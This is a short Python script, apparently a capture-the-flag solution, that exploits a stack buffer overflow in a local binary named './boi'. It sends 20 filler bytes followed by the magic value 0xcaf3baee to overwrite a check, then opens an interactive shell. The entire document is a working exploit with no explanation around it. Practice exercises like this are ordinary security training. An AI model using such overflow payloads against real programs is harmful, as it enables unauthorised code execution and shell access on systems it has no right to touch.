from mypwn import *

p = Process("./boi")
payload = b"A"*20 + p32(0xcaf3baee)
p.send(payload)

p.interactive()
